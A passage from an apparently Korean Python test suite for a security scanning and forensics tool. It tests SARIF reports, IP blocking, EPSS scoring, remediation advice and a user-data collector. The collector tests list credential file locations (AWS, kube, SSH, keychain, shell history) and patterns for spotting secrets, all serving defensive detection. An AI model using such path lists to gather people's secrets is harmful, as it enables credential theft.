             "isms_p_control":"2.10.1",
             "collected_at":"2026-03-14T09:00:00"},
        ]
        out = str(tmp_path / "evidence.json")
        path = nr.generate_evidence_report(findings, out,
                                            investigator="테스트",
                                            case_number="CASE-001")
        assert os.path.exists(path)
        import json
        data = json.load(open(path))
        assert data["document_type"] == "디지털 포렌식 증거 체인 보고서"
        assert data["evidence_hash"] != ""
        assert len(data["evidence_chain"]) == 1
        assert data["evidence_chain"][0]["law_refs"] == ["개인정보보호법 제29조"]


class TestSARIFForensic:

    def test_build_forensic_sarif(self):
        from reports.sarif import build_forensic_sarif
        findings = [
            {"severity":"CRITICAL","solution_id":"apache","solution_name":"Apache",
             "category":"web_server","context":"SQL Injection",
             "source_path":"/var/log/apache2/access.log",
             "collected_at":"2026-03-14T09:00:00"},
        ]
        sarif = build_forensic_sarif(findings)
        assert sarif["version"] == "2.1.0"
        assert len(sarif["runs"]) == 1
        assert len(sarif["runs"][0]["results"]) == 1
        assert sarif["runs"][0]["results"][0]["level"] == "error"

    def test_save_forensic_sarif(self, tmp_path):
        from reports.sarif import save_forensic_sarif
        findings = [
            {"severity":"HIGH","solution_name":"Redis",
             "category":"database","context":"FLUSHALL",
             "collected_at":"2026-03-14T09:00:00"},
        ]
        out = str(tmp_path / "forensic.sarif")
        path = save_forensic_sarif(findings, out)
        assert os.path.exists(path)
        import json
        sarif = json.load(open(path))
        assert sarif["version"] == "2.1.0"

    def test_sarif_rule_extraction(self):
        from reports.sarif import build_forensic_sarif
        findings = [
            {"severity":"CRITICAL","rule_id":"FORENS-BRUTE-001",
             "solution_name":"OpenSSH","category":"auth",
             "context":"Brute force from 1.2.3.4",
             "collected_at":"2026-03-14T09:00:00"},
            {"severity":"HIGH","rule_id":"FORENS-SCAN-001",
             "solution_name":"Snort","category":"ids_ips",
             "context":"Nmap scan detected",
             "collected_at":"2026-03-14T09:01:00"},
        ]
        sarif = build_forensic_sarif(findings)
        rules = sarif["runs"][0]["tool"]["driver"]["rules"]
        rule_ids = {r["id"] for r in rules}
        assert "FORENS-BRUTE-001" in rule_ids
        assert "FORENS-SCAN-001" in rule_ids


class TestIPBlocker:

    def test_init_dry_run(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        blocker = IPBlocker(log_path=str(tmp_path/"log.json"), dry_run=True)
        assert blocker.dry_run is True

    def test_private_ip_detection(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        b = IPBlocker(log_path=str(tmp_path/"log.json"), dry_run=True)
        assert b._is_private_ip("192.168.1.100") is True
        assert b._is_private_ip("10.0.0.1") is True
        assert b._is_private_ip("172.16.0.1") is True
        assert b._is_private_ip("185.220.101.1") is False
        assert b._is_private_ip("8.8.8.8") is False

    def test_block_dry_run(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        b = IPBlocker(log_path=str(tmp_path/"log.json"), dry_run=True)
        result = b.block_ips([
            {"ip":"185.220.101.1","attempts":15,"severity":"CRITICAL"}
        ], threshold=10)
        assert result["dry_run"] is True
        assert len(result["blocked"]) == 1
        assert result["blocked"][0]["ip"] == "185.220.101.1"

    def test_block_private_ip_skipped(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        b = IPBlocker(log_path=str(tmp_path/"log.json"), dry_run=True)
        result = b.block_ips([
            {"ip":"192.168.1.100","attempts":100,"severity":"CRITICAL"}
        ], threshold=10)
        assert len(result["blocked"]) == 0
        assert len(result["skipped"]) == 1

    def test_block_below_threshold(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        b = IPBlocker(log_path=str(tmp_path/"log.json"), dry_run=True)
        result = b.block_ips([
            {"ip":"1.2.3.4","attempts":3,"severity":"HIGH"}
        ], threshold=10)
        assert len(result["blocked"]) == 0
        assert len(result["skipped"]) == 1

    def test_log_persistence(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        log = str(tmp_path/"log.json")
        b = IPBlocker(log_path=log, dry_run=True)
        b.block_ips([{"ip":"5.6.7.8","attempts":20,"severity":"CRITICAL"}],
                    threshold=10)
        # 새 인스턴스에서 로그 로드
        b2 = IPBlocker(log_path=log, dry_run=True)
        assert len(b2.get_blocked_list()) == 1
        assert b2.get_blocked_list()[0]["ip"] == "5.6.7.8"

    def test_get_method(self, tmp_path):
        from forensic.collectors.ip_blocker import IPBlocker
        import platform
        b = IPBlocker(log_path=str(tmp_path/"log.json"))
        method = b._get_method()
        plat = platform.system().lower()
        expected = {"linux":"iptables/ufw","windows":"netsh","darwin":"pf"}
        assert method == expected.get(plat,"unknown")


# ══ EPSS + 티켓 테스트 ═══════════════════════════════════════════════════════
class TestEPSSScorer:

    @pytest.fixture
    def scorer(self, tmp_path):
        from cve_pipeline.epss_scorer import EPSSScorer
        return EPSSScorer(db_path=str(tmp_path/"epss.db"))

    def test_init(self, scorer):
        assert scorer is not None

    def test_stats_structure(self, scorer):
        s = scorer.stats()
        assert "epss_cached" in s
        assert "kev_loaded" in s
        assert "thresholds" in s
        assert "formula" in s

    def test_epss_to_severity(self, scorer):
        assert scorer._epss_to_severity(0.8) == "CRITICAL"
        assert scorer._epss_to_severity(0.5) == "HIGH"
        assert scorer._epss_to_severity(0.2) == "MEDIUM"
        assert scorer._epss_to_severity(0.05) == "LOW"

    def test_nextsast_score_basic(self, scorer):
        # CVSS 9.0, EPSS 0, no KEV
        s = scorer.calculate_nextsast_score("CVE-2021-44228", 9.0, 0.0, False)
        assert abs(s - 5.4) < 0.1  # 9.0 × 0.6

    def test_nextsast_score_kev_boost(self, scorer):
        # KEV 있을 때 +2.0
        s_no  = scorer.calculate_nextsast_score("X", 9.0, 0.5, False)
        s_kev = scorer.calculate_nextsast_score("X", 9.0, 0.5, True)
        assert s_kev - s_no == pytest.approx(2.0, abs=0.01)

    def test_nextsast_score_kr_boost(self, scorer):
        # KR 심각 경보 1.35 배
        s_normal = scorer.calculate_nextsast_score("X", 7.0, 0.3, False, 1.0)
        s_boost  = scorer.calculate_nextsast_score("X", 7.0, 0.3, False, 1.35)
        assert s_boost > s_normal

    def test_nextsast_score_max(self, scorer):
        # 최대값 15 초과 방지
        s = scorer.calculate_nextsast_score("X", 10.0, 1.0, True, 2.0)
        assert s <= 15.0

    def test_prioritize_findings_sorted(self, scorer):
        findings = [
            {"rule_id":"LOW-001","severity":"MEDIUM","cvss_base":5.0,
             "tags":[],"message":"low","filepath":"a.py"},
            {"rule_id":"HIGH-001","severity":"CRITICAL","cvss_base":9.8,
             "tags":[],"message":"high","filepath":"b.py"},
        ]
        result = scorer.prioritize_findings(findings)
        assert len(result) == 2
        # CRITICAL이 먼저
        assert result[0]["severity"] in ("CRITICAL","HIGH")

    def test_prioritize_no_crash(self, scorer):
        """빈 findings에서 크래시 없음"""
        result = scorer.prioritize_findings([])
        assert result == []

    def test_thresholds(self, scorer):
        from cve_pipeline.epss_scorer import EPSS_THRESHOLDS
        assert EPSS_THRESHOLDS["CRITICAL"] >= 0.5
        assert EPSS_THRESHOLDS["LOW"] == 0.0


class TestTicketCreator:

    def test_init_dry_run(self):
        from forensic.reporters import TicketCreator
        tc = TicketCreator(config={"dry_run":True})
        assert tc._dry_run is True

    def test_build_issue(self):
        from forensic.reporters import TicketCreator
        tc = TicketCreator()
        finding = {
            "severity":"CRITICAL","rule_id":"ULTRA-SQLI-001",
            "message":"SQL Injection 탐지","filepath":"app.py",
            "cvss_base":9.8,"category":"injection",
            "isms_p_control":"2.10.1",
            "law_refs":["개인정보보호법 제29조"],
            "remediation":"PreparedStatement 사용",
            "epss_score":0.85,"epss_percentile":0.99,"in_kev":True,
            "nextsast_score":13.5,
        }
        title, body = tc._build_issue(finding)
        assert "CRITICAL" in title
        assert "ULTRA-SQLI-001" in title
        assert "개인정보보호법" in body
        assert "PreparedStatement" in body
        assert "KEV" in body

    def test_create_tickets_no_platform(self, tmp_path):
        from forensic.reporters import TicketCreator
        tc = TicketCreator(config={
            "dry_run":True,
            "local_dir": str(tmp_path/"issues"),
        })
        findings = [
            {"severity":"CRITICAL","rule_id":"T-001",
             "message":"test","filepath":"a.py","cvss_base":9.0,
             "law_refs":[]},
        ]
        result = tc.create_tickets(findings)
        assert "created" in result or "skipped" in result

    def test_create_tickets_below_threshold(self):
        from forensic.reporters import TicketCreator
        tc = TicketCreator(config={"min_severity":"CRITICAL","dry_run":True})
        findings = [
            {"severity":"MEDIUM","rule_id":"T-001",
             "message":"test","filepath":"a.py"},
        ]
        result = tc.create_tickets(findings)
        assert result.get("skipped") is True

    def test_github_dry_run(self):
        from forensic.reporters import TicketCreator
        tc = TicketCreator(config={
            "github_token":"fake","github_repo":"owner/repo",
            "dry_run":True,
        })
        finding = {"severity":"CRITICAL","rule_id":"T-001",
                   "message":"msg","filepath":"a.py","cvss_base":9.0,
                   "law_refs":[]}
        title, body = tc._build_issue(finding)
        r = tc._create_github_issue(title, body, finding)
        assert r.get("ok") is True
        assert r.get("dry_run") is True

    def test_local_issue_save(self, tmp_path):
        from forensic.reporters import TicketCreator
        tc = TicketCreator(config={
            "dry_run":True,
            "local_dir":str(tmp_path/"issues"),
        })
        finding = {"severity":"HIGH","rule_id":"T-001",
                   "message":"SQL injection","filepath":"db.py",
                   "cvss_base":8.0,"law_refs":[]}
        title, body = tc._build_issue(finding)
        r = tc._save_local_issue(title, body, finding)
        assert r["ok"] is True
        assert os.path.exists(r["file"])
        content = open(r["file"], encoding="utf-8").read()
        assert "HIGH" in content


# ══ 스캔 비교 + 커스텀 룰 테스트 ═════════════════════════════════════════════
class TestScanComparator:

    @pytest.fixture
    def comparator(self, tmp_path):
        from scanner.scan_comparator import ScanComparator
        return ScanComparator(db_path=str(tmp_path/"cmp.db"))

    @pytest.fixture
    def findings_pair(self):
        base = [
            {"rule_id":"R1","severity":"CRITICAL","filepath":"a.py","line":1,
             "message":"SQL Injection","isms_p_control":"2.10.1"},
            {"rule_id":"R2","severity":"HIGH","filepath":"b.py","line":5,
             "message":"XSS"},
            {"rule_id":"R3","severity":"MEDIUM","filepath":"c.py","line":10,
             "message":"Weak Crypto"},
        ]
        head = [
            {"rule_id":"R2","severity":"HIGH","filepath":"b.py","line":5,
             "message":"XSS"},
            {"rule_id":"R4","severity":"CRITICAL","filepath":"d.py","line":2,
             "message":"RCE"},
        ]
        return base, head

    def test_compare_new(self, comparator, findings_pair):
        base, head = findings_pair
        r = comparator.compare(base, head)
        assert r["summary"]["new_count"] == 1
        assert r["new_findings"][0]["rule_id"] == "R4"

    def test_compare_fixed(self, comparator, findings_pair):
        base, head = findings_pair
        r = comparator.compare(base, head)
        assert r["summary"]["fixed_count"] == 2
        fixed_ids = {f["rule_id"] for f in r["fixed_findings"]}
        assert "R1" in fixed_ids
        assert "R3" in fixed_ids

    def test_compare_persisted(self, comparator, findings_pair):
        base, head = findings_pair
        r = comparator.compare(base, head)
        assert r["summary"]["persisted_count"] == 1

    def test_compare_trend_improved(self, comparator):
        base = [{"rule_id":"R1","severity":"CRITICAL","filepath":"a.py","line":1,"message":"X"}]*5
        head = [{"rule_id":"R1","severity":"CRITICAL","filepath":"a.py","line":1,"message":"X"}]*2
        r = comparator.compare(base, head)
        assert r["summary"]["overall_trend"] == "improved"

    def test_compare_trend_worsened(self, comparator):
        base = [{"rule_id":"R1","severity":"HIGH","filepath":"a.py","line":1,"message":"X"}]
        head = [{"rule_id":"R1","severity":"HIGH","filepath":"a.py","line":1,"message":"X"},
                {"rule_id":"R2","severity":"CRITICAL","filepath":"b.py","line":2,"message":"Y"}]
        r = comparator.compare(base, head)
        assert r["summary"]["overall_trend"] == "worsened"

    def test_html_report_generated(self, comparator, findings_pair, tmp_path):
        base, head = findings_pair
        result = comparator.compare(base, head)
        out = str(tmp_path / "diff.html")
        comparator.generate_diff_report(result, out)
        assert os.path.exists(out)
        content = open(out, encoding="utf-8").read()
        assert "신규 발견" in content
        assert "해결된 취약점" in content

    def test_save_and_trend(self, comparator):
        findings = [
            {"rule_id":"R1","severity":"HIGH","filepath":"a.py","line":1,"message":"X"}
        ]
        sid = comparator.save_snapshot(findings, project="test_project")
        assert sid.startswith("SCAN-")
        trend = comparator.get_trend("test_project")
        assert len(trend) >= 1

    def test_stats(self, comparator):
        s = comparator.stats()
        assert "snapshots" in s
        assert "comparisons" in s


class TestCustomRuleManager:

    @pytest.fixture
    def mgr(self, tmp_path):
        from scanner.custom_rule_manager import CustomRuleManager
        return CustomRuleManager(
            db_path=str(tmp_path/"rules.db"),
            rules_dir=str(tmp_path/"rules/"),
        )

    def test_add_rule_valid(self, mgr):
        r = mgr.add_rule({
            "id":"CUSTOM-TEST-001",
            "name":"테스트 룰",
            "severity":"HIGH",
            "patterns":[r"eval\s*\(.*request"],
            "languages":["python"],
        })
        assert r["ok"] is True
        assert r["rule_id"] == "CUSTOM-TEST-001"

    def test_add_rule_missing_id(self, mgr):
        r = mgr.add_rule({"name":"test","severity":"HIGH","patterns":["x"]})
        assert r["ok"] is False
        assert len(r["errors"]) >= 1

    def test_add_rule_invalid_severity(self, mgr):
        r = mgr.add_rule({"id":"X-001","name":"x","severity":"EXTREME","patterns":["x"]})
        assert r["ok"] is False

    def test_add_rule_invalid_pattern(self, mgr):
        r = mgr.add_rule({
            "id":"CUSTOM-002","name":"test","severity":"HIGH",
            "patterns":["[invalid(regex"]
        })
        assert r["ok"] is False

    def test_test_rule_matched(self, mgr):
        mgr.add_rule({
            "id":"CUSTOM-003","name":"t","severity":"HIGH",
            "patterns":[r"eval\s*\(.*user"]
        })
        r = mgr.test_rule("CUSTOM-003", "eval(user_input)", "python")
        assert r["ok"] is True
        assert r["matched"] is True
        assert r["count"] >= 1

    def test_test_rule_not_matched(self, mgr):
        mgr.add_rule({
            "id":"CUSTOM-004","name":"t","severity":"HIGH",
            "patterns":[r"eval\s*\(.*malicious"]
        })
        r = mgr.test_rule("CUSTOM-004", "safe_code()", "python")
        assert r["matched"] is False

    def test_enable_disable(self, mgr):
        mgr.add_rule({"id":"CUSTOM-005","name":"t","severity":"HIGH",
                       "patterns":["x"]})
        assert mgr.disable_rule("CUSTOM-005") is True
        rules = mgr.list_rules(enabled_only=True)
        assert not any(r["rule_id"]=="CUSTOM-005" for r in rules)
        assert mgr.enable_rule("CUSTOM-005") is True

    def test_delete_rule(self, mgr):
        mgr.add_rule({"id":"CUSTOM-DEL","name":"t","severity":"HIGH",
                       "patterns":["x"]})
        assert mgr.delete_rule("CUSTOM-DEL") is True
        rules = mgr.list_rules()
        assert not any(r["rule_id"]=="CUSTOM-DEL" for r in rules)

    def test_get_as_ultra_rules(self, mgr):
        mgr.add_rule({"id":"CUSTOM-ULT","name":"t","severity":"CRITICAL",
                       "patterns":[r"dangerous\("],"languages":["python"]})
        ultra = mgr.get_as_ultra_rules()
        assert len(ultra) >= 1
        assert any(u.id == "CUSTOM-ULT" for u in ultra)

    def test_stats(self, mgr):
        mgr.add_rule({"id":"CUSTOM-STAT","name":"t","severity":"HIGH",
                       "patterns":["x"]})
        s = mgr.stats()
        assert s["total"] >= 1
        assert "enabled" in s
        assert "by_severity" in s

    def test_export_rules(self, mgr, tmp_path):
        mgr.add_rule({"id":"CUSTOM-EXP","name":"export test",
                       "severity":"HIGH","patterns":["x"]})
        out = str(tmp_path/"export.json")
        mgr.export_rules(out)
        import json
        data = json.load(open(out))
        assert "rules" in data
        assert len(data["rules"]) >= 1


# ══ ProjectManager + ThreatHuntLibrary 테스트 ════════════════════════════════
class TestProjectManager:

    @pytest.fixture
    def pm(self, tmp_path):
        from scanner.project_manager import ProjectManager
        return ProjectManager(db_path=str(tmp_path/"projects.db"))

    def test_create_org(self, pm):
        r = pm.create_org("nara","국가기록원","admin@nara.go.kr")
        assert r["ok"] is True
        assert r["org_id"] == "nara"

    def test_create_org_duplicate(self, pm):
        pm.create_org("dup","테스트")
        r = pm.create_org("dup","중복")
        assert r["ok"] is False

    def test_get_org(self, pm):
        pm.create_org("nara","국가기록원")
        org = pm.get_org("nara")
        assert org is not None
        assert org["name"] == "국가기록원"

    def test_create_project(self, pm):
        pm.create_org("org1","테스트기관")
        r = pm.create_project("proj-1","org1","기록관리 SAST",
                               scan_path="./src",
                               fail_on="HIGH",
                               schedule_cron="0 9 * * 1")
        assert r["ok"] is True
        assert r["project_id"] == "proj-1"

    def test_get_project(self, pm):
        pm.create_org("org2","기관2")
        pm.create_project("proj-2","org2","보안점검")
        p = pm.get_project("proj-2")
        assert p is not None
        assert p["name"] == "보안점검"

    def test_list_projects(self, pm):
        pm.create_org("org3","기관3")
        pm.create_project("proj-3a","org3","A")
        pm.create_project("proj-3b","org3","B")
        projs = pm.list_projects("org3")
        assert len(projs) == 2

    def test_record_scan_pass(self, pm):
        pm.create_org("org4","기관4")
        pm.create_project("proj-4","org4","테스트",fail_on="CRITICAL")
        findings = [
            {"severity":"HIGH","rule_id":"H1","filepath":"a.py","message":"x"}
        ]
        result = pm.record_scan("proj-4","SCAN-001",findings)
        assert result == "passed"  # fail_on=CRITICAL인데 HIGH만 있으므로

    def test_record_scan_fail(self, pm):
        pm.create_org("org5","기관5")
        pm.create_project("proj-5","org5","테스트",fail_on="HIGH")
        findings = [
            {"severity":"CRITICAL","rule_id":"C1","filepath":"b.py","message":"y"}
        ]
        result = pm.record_scan("proj-5","SCAN-002",findings)
        assert result == "failed"  # fail_on=HIGH인데 CRITICAL 있음

    def test_scan_history(self, pm):
        pm.create_org("org6","기관6")
        pm.create_project("proj-6","org6","이력테스트")
        pm.record_scan("proj-6","S1",[])
        pm.record_scan("proj-6","S2",[{"severity":"HIGH","rule_id":"R1","filepath":"a.py","message":"x"}])
        hist = pm.get_scan_history("proj-6")
        assert len(hist) == 2

    def test_cron_matches(self, pm):
        from datetime import datetime
        # 월요일 09:00
        dt = datetime(2026,3,16,9,0)
        assert pm._cron_matches("0 9 * * 1", dt) is True
        # 토요일은 매칭 안됨
        assert pm._cron_matches("0 9 * * 1", datetime(2026,3,14,9,0)) is False

    def test_cron_step(self, pm):
        from datetime import datetime
        # */6 시간마다 — 0, 6, 12, 18
        assert pm._cron_matches("0 */6 * * *", datetime(2026,3,14,12,0)) is True
        assert pm._cron_matches("0 */6 * * *", datetime(2026,3,14,7,0))  is False

    def test_stats(self, pm):
        s = pm.stats()
        assert "organizations" in s
        assert "projects" in s
        assert "scheduled" in s
        assert "scheduler_running" in s


class TestThreatHuntLibrary:

    @pytest.fixture
    def lib(self, tmp_path):
        from scanner.threat_hunt_library import ThreatHuntLibrary
        return ThreatHuntLibrary(
            base_dir=str(tmp_path),
            library_db=str(tmp_path/"hunt.db"),
        )

    def test_builtin_queries_count(self):
        from scanner.threat_hunt_library import BUILTIN_HUNT_QUERIES
        assert len(BUILTIN_HUNT_QUERIES) >= 20

    def test_kr_specific_queries(self):
        from scanner.threat_hunt_library import BUILTIN_HUNT_QUERIES
        kr_queries = [q for q in BUILTIN_HUNT_QUERIES
                      if q["id"].startswith("HUNT-KR")]
        assert len(kr_queries) >= 3

    def test_all_tactics_covered(self):
        from scanner.threat_hunt_library import BUILTIN_HUNT_QUERIES
        tactics = {q.get("tactic","") for q in BUILTIN_HUNT_QUERIES}
        required = {"Initial Access","Execution","Persistence",
                    "Credential Access","Exfiltration","Impact"}
        for t in required:
            assert t in tactics, f"전술 없음: {t}"

    def test_stats(self, lib):
        s = lib.stats()
        assert s["builtin_queries"] >= 20
        assert "by_tactic" in s
        assert "kr_specific" in s
        assert s["kr_specific"] >= 3

    def test_list_queries(self, lib):
        queries = lib.list_queries()
        assert len(queries) >= 20
        assert all("id" in q for q in queries)
        assert all("severity" in q for q in queries)

    def test_run_all_no_db(self, lib):
        """DB 없어도 크래시 없음"""
        result = lib.run_all()
        assert "total_queries" in result
        assert "triggered" in result
        assert result["triggered"] == 0  # DB 없으면 0건

    def test_add_custom_query(self, lib):
        r = lib.add_custom_query({
            "id":       "HUNT-CUSTOM-001",
            "name":     "테스트 쿼리",
            "tactic":   "Exfiltration",
            "severity": "HIGH",
            "patterns": [r"test_data.*upload"],
            "targets":  ["solution_db"],
            "fields":   ["context"],
        })
        assert r["ok"] is True
        assert r["query_id"] == "HUNT-CUSTOM-001"

    def test_custom_query_in_list(self, lib):
        lib.add_custom_query({
            "id":"HUNT-C-002","name":"테스트2",
            "patterns":["x"],"targets":["solution_db"],
        })
        queries = lib.list_queries()
        assert any(q["id"]=="HUNT-C-002" for q in queries)

    def test_run_query_by_id_not_found(self, lib):
        r = lib.run_query_by_id("HUNT-NONEXISTENT")
        assert r is None

    def test_run_specific_query(self, lib):
        r = lib.run_query_by_id("HUNT-IA-001")
        assert r is not None
        assert r["query_id"] == "HUNT-IA-001"
        assert "hits" in r
        assert "results" in r

    def test_get_history(self, lib):
        lib.run_query_by_id("HUNT-IA-001")
        hist = lib.get_history()
        assert len(hist) >= 1


# ══ RemediationAdvisor 테스트 ═════════════════════════════════════════════════
class TestRemediationAdvisor:

    @pytest.fixture
    def advisor(self):
        from scanner.remediation_advisor import RemediationAdvisor
        return RemediationAdvisor(config={"dry_run":True})

    def test_get_advice_sqli(self, advisor):
        f = {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL",
             "filepath":"app.py","line":5,"message":"SQL Injection"}
        adv = advisor.get_advice(f, "python")
        assert adv["title"] == "SQL Injection 취약점 수정"
        assert adv["patch"] is not None
        assert "vuln" in adv["patch"]
        assert "safe" in adv["patch"]

    def test_get_advice_cred(self, advisor):
        f = {"rule_id":"ULTRA-CRED-001","severity":"CRITICAL","filepath":"config.py"}
        adv = advisor.get_advice(f, "javascript")
        assert "하드코딩" in adv["title"]
        assert adv["patch"]["lang"] if "lang" in adv.get("patch",{}) else True

    def test_get_advice_unknown_rule(self, advisor):
        f = {"rule_id":"UNKNOWN-999","severity":"LOW","filepath":"x.py"}
        adv = advisor.get_advice(f)
        assert "title" in adv
        assert "quick_fix" in adv

    def test_language_detection(self, advisor):
        assert advisor._detect_language({"filepath":"main.py"}) == "python"
        assert advisor._detect_language({"filepath":"index.js"}) == "javascript"
        assert advisor._detect_language({"filepath":"Main.java"}) == "java"
        assert advisor._detect_language({"filepath":"main.tf"}) == "terraform"
        assert advisor._detect_language({"filepath":"main.go"}) == "go"

    def test_build_plan(self, advisor):
        findings = [
            {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL","filepath":"a.py"},
            {"rule_id":"ULTRA-XSS-001","severity":"HIGH","filepath":"b.py"},
            {"rule_id":"ULTRA-CMD-001","severity":"HIGH","filepath":"c.py"},
        ]
        plan = advisor.build_remediation_plan(findings)
        assert plan["total"] == 3
        assert "immediate" in plan
        assert "by_priority" in plan
        assert "advice" in plan
        assert len(plan["advice"]) == 3

    def test_build_plan_empty(self, advisor):
        plan = advisor.build_remediation_plan([])
        assert plan["total"] == 0
        assert plan["immediate"] == 0

    def test_create_pr_dry_run(self, advisor):
        findings = [{"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL",
                     "filepath":"app.py"}]
        r = advisor.create_remediation_pr(findings)
        assert r["ok"] is True
        assert r["dry_run"] is True
        assert "title" in r
        assert "NextSAST" in r["title"]

    def test_generate_markdown(self, advisor, tmp_path):
        findings = [
            {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL",
             "filepath":"app.py","line":5},
            {"rule_id":"ULTRA-CRED-001","severity":"CRITICAL",
             "filepath":"config.py","line":1},
        ]
        out = str(tmp_path/"patches.md")
        path = advisor.generate_markdown_report(findings, out)
        assert os.path.exists(path)
        content = open(path, encoding="utf-8").read()
        assert "NextSAST" in content
        assert "SQL Injection" in content
        assert "하드코딩" in content

    def test_remediation_db_coverage(self):
        from scanner.remediation_advisor import REMEDIATION_DB
        assert len(REMEDIATION_DB) >= 7
        # 핵심 취약점 커버리지
        keys = list(REMEDIATION_DB.keys())
        assert any("SQLI" in k for k in keys)
        assert any("XSS" in k for k in keys)
        assert any("CRED" in k for k in keys)
        assert any("PII" in k for k in keys)
        assert any("CMD" in k for k in keys)

    def test_advice_has_law_refs_for_pii(self, advisor):
        f = {"rule_id":"ULTRA-PII-KR-001","severity":"HIGH","filepath":"user.py"}
        adv = advisor.get_advice(f)
        assert len(adv.get("law_refs",[])) >= 1
        assert any("개인정보보호법" in r for r in adv["law_refs"])


# ══ UserdataCollector 테스트 ══════════════════════════════════════════════════
class TestUserdataCollector:

    @pytest.fixture
    def collector(self, tmp_path):
        from forensic.collectors.userdata_collector import UserdataCollector
        return UserdataCollector(
            db_path=str(tmp_path/"ud.db"),
            output_dir=str(tmp_path/"out"),
        )

    def test_init(self, collector):
        assert collector is not None
        import platform
        assert collector._platform == platform.system().lower()

    def test_path_map_defined(self, collector):
        path_map = collector._get_path_map()
        assert isinstance(path_map, dict)
        assert len(path_map) >= 5

    def test_sensitive_patterns(self):
        from forensic.collectors.userdata_collector import SENSITIVE_PATTERNS
        assert len(SENSITIVE_PATTERNS) >= 7
        assert "주민등록번호" in SENSITIVE_PATTERNS
        assert "신용카드" in SENSITIVE_PATTERNS
        assert "AWS 키" in SENSITIVE_PATTERNS
        assert "SSH 개인키" in SENSITIVE_PATTERNS

    def test_ssn_pattern_matches(self, tmp_path, collector):
        """주민등록번호 패턴 탐지"""
        testfile = tmp_path / "test_data.txt"
        testfile.write_text("사용자 ID: 901231-1234567 등록")
        item = collector._process_file("SID","test",str(testfile), False)
        assert item is not None
        import json
        findings = json.loads(item.get("findings","[]"))
        assert any(f["pattern"] == "주민등록번호" for f in findings)
        assert item["severity"] == "CRITICAL"

    def test_aws_key_pattern_matches(self, tmp_path, collector):
        testfile = tmp_path / "config.env"
        testfile.write_text("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE")
        item = collector._process_file("SID","test",str(testfile), False)
        assert item is not None
        import json
        findings = json.loads(item.get("findings","[]"))
        assert any(f["pattern"] == "AWS 키" for f in findings)

    def test_ssh_key_pattern_matches(self, tmp_path, collector):
        testfile = tmp_path / "id_rsa"
        testfile.write_text("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAK...")
        item = collector._process_file("SID","test",str(testfile), False)
        assert item is not None
        import json
        findings = json.loads(item.get("findings","[]"))
        assert any(f["pattern"] == "SSH 개인키" for f in findings)
        assert item["severity"] == "CRITICAL"

    def test_collect_single_file(self, tmp_path, collector):
        """단일 파일 처리"""
        testfile = tmp_path / "normal.txt"
        testfile.write_text("일반 텍스트 내용")
        item = collector._process_file("SID","test",str(testfile), False)
        assert item is not None
        assert item["severity"] == "INFO"

    def test_incremental_skip(self, tmp_path, collector):
        """증분 수집 — 변경 없으면 스킵"""
        testfile = tmp_path / "skip.txt"
        testfile.write_text("내용")
        # 1회 수집
        item1 = collector._process_file("SID","test",str(testfile), False)
        assert item1 is not None
        # 증분 수집 (변경 없음 → None)
        item2 = collector._process_file("SID","test",str(testfile), True)
        assert item2 is None

    def test_collect_all_runs(self, collector):
        """collect_all 실행 — 크래시 없음"""
        result = collector.collect_all(incremental=False)
        assert "platform" in result
        assert "files_scanned" in result
        assert "findings" in result
        assert result["files_scanned"] >= 0

    def test_stats_structure(self, collector):
        s = collector.stats()
        assert "platform" in s
        assert "total_items" in s
        assert "sensitive_count" in s
        assert "by_severity" in s
        assert "sensitive_by_pattern" in s

    def test_get_sensitive_findings_empty(self, collector):
        results = collector.get_sensitive_findings("CRITICAL")
        assert isinstance(results, list)

    def test_windows_paths_defined(self):
        from forensic.collectors.userdata_collector import WIN_USER_PATHS
        assert "appdata_roaming" in WIN_USER_PATHS
        assert "appdata_local" in WIN_USER_PATHS
        assert "temp" in WIN_USER_PATHS
        assert "startup" in WIN_USER_PATHS
        assert "powershell_history" in WIN_USER_PATHS

    def test_linux_paths_defined(self):
        from forensic.collectors.userdata_collector import LINUX_USER_PATHS
        assert "xdg_cache" in LINUX_USER_PATHS
        assert "xdg_config" in LINUX_USER_PATHS
        assert "bash_history" in LINUX_USER_PATHS
        assert "aws_credentials" in LINUX_USER_PATHS
        assert "kube_config" in LINUX_USER_PATHS
        assert "docker_config" in LINUX_USER_PATHS
        assert "ssh_authorized" in LINUX_USER_PATHS

    def test_macos_paths_defined(self):
        from forensic.collectors.userdata_collector import MACOS_USER_PATHS
        assert "app_support" in MACOS_USER_PATHS
        assert "caches" in MACOS_USER_PATHS
        assert "logs" in MACOS_USER_PATHS
        assert "keychain" in MACOS_USER_PATHS
        assert "aws_credentials" in MACOS_USER_PATHS

    def test_priority_levels(self):
        from forensic.collectors.userdata_collector import (
            WIN_USER_PATHS, LINUX_USER_PATHS, MACOS_USER_PATHS
        )
        for path_map in [WIN_USER_PATHS, LINUX_USER_PATHS, MACOS_USER_PATHS]:
            for key, info in path_map.items():
                p = info.get("priority", 3)
                assert 1 <= p <= 3, f"{key} priority={p} 범위 초과"


# ══ IntlAgencyCollector + ContinuousUpdater 테스트 ═══════════════════════════
class TestIntlAgencyCollector:

    @pytest.fixture
    def coll(self, tmp_path):
        from global_intel.collectors.intl_agency_collector import IntlAgencyCollector
        return IntlAgencyCollector(db_path=str(tmp_path/"intl.db"))

    def test_catalog_count(self):
        from global_intel.collectors.intl_agency_collector import AGENCY_CATALOG
        assert len(AGENCY_CATALOG) >= 20

    def test_all_countries_covered(self):
        from global_intel.collectors.intl_agency_collector import AGENCY_CATALOG
        countries = {a["country"] for a in AGENCY_CATALOG}
        required  = {"KR","US","GB","JP","AU","CA","EU","DE","CN","INTL"}
        for c in required:
            assert c in countries, f"국가 없음: {c}"

    def test_kr_relevance_values(self):
        from global_intel.collectors.intl_agency_collector import KR_RELEVANCE
        assert KR_RELEVANCE["KR"] >= 2.0
        assert KR_RELEVANCE["US"] >= 1.3
        assert KR_RELEVANCE["CN"] >= 1.3

    def test_priority_levels(self):
        from global_intel.collectors.intl_agency_collector import AGENCY_CATALOG
